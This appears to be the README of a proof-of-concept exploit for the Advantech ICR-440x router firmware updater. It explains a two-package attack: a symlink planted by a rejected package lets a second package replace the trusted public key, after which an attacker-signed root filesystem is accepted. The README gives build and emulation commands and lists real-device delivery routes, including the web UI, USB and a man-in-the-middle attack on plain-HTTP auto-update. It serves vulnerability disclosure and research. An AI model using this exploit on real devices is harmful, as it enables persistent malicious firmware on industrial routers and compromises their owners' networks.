# PoC — Advantech ICR-440x 6.5.4 (B05-02): two-package signature-check bypass

## Files
- `build_evil_pkg.py` — builds the update packages (same container as the vendor package: gzip + GNU tar).
  - `stageA`: only member `x -> ../etc/ssl` (symlink). `fwupdate -i` rejects the package but leaves `/tmp/x`.
  - `stageB`: `x/pubkey.pem` (attacker RSA-4096 public key) + `rootfs` + `rootfs.sig` (attacker signature).
    BusyBox tar writes `x/pubkey.pem` through the planted link onto `/etc/ssl/pubkey.pem`.
  - `symlink`, `control`: negative controls (single archive / untouched anchor).
- `emulate_fwupdate.sh`, `abox.sh`, `xl.c` — run the **real vendor updater** (`/usr/sbin/fwupdate` →
  `/usr/bin/abox`, aarch64) under `qemu-aarch64 -L /` in a bubblewrap sandbox whose `/` is a copy of the
  extracted rootfs (uid 0, tmpfs on `/tmp`, `/etc/ssl`, `/var`).
- `logs/` — captured outputs (see the README of the report); `abox_disassembly.txt` — capstone excerpts.

## Build the packages
```sh
openssl genrsa -out attacker.key 4096
openssl rsa -in attacker.key -pubout -out attacker_pub.pem
python3 build_evil_pkg.py stageA.bin attacker.key stageA
python3 build_evil_pkg.py stageB.bin attacker.key stageB      # optional 4th arg: a real ext4 image
python3 build_evil_pkg.py control.bin attacker.key control
python3 build_evil_pkg.py symlink.bin attacker.key symlink    # single-archive variant (does not work)
```

## Emulate (needs qemu-aarch64, bwrap, gcc with static libc, dash)
```sh
# 1. extract the rootfs: unzip -> gunzip -> tar (rootfs, rootfs.sig, ICR-440x.ver) -> ext4 image "rootfs"
#    debugfs -R "rdump / R" rootfs        (keeps symlinks; 7z/p7zip turn symlinks into short regular files)
# 2. run the real updater on the two packages, in order
sh emulate_fwupdate.sh R ./work attacker_pub.pem stageA.bin stageB.bin
#    Checking firmware validity... invalid image   (exit code 4)   <- /tmp/x -> ../etc/ssl now exists
#    Checking firmware validity... ok              <- attacker-signed image accepted
sh emulate_fwupdate.sh R ./work attacker_pub.pem control.bin      # -> invalid image (rejected)
sh emulate_fwupdate.sh R ./work attacker_pub.pem symlink.bin      # -> invalid image (rejected)
```
`emulate_fwupdate.sh` writes only inside `<workdir>` and blocks the vendor flash step
(`cat /dev/zero | /tmp/rootfs > <partition>`), so nothing is flashed.

## On a device (not performed — static + emulation analysis only)
Two update submissions in the same uptime, e.g. through the web "Firmware upgrade" dialogue, the CLI
(`fwupdate -i stageA.bin` then `fwupdate -i stageB.bin`), USB auto-update, or a MITM on the auto-update
download once the administrator has enabled auto-update (`AUTOUP_FIRMWARE=1`; transport is plain HTTP by
default, `AUTOUP_SKIP_TLS=1`). After the second run the updater backs up the configuration, writes
`/tmp/rootfs` to the inactive rootfs partition and switches the boot slot.
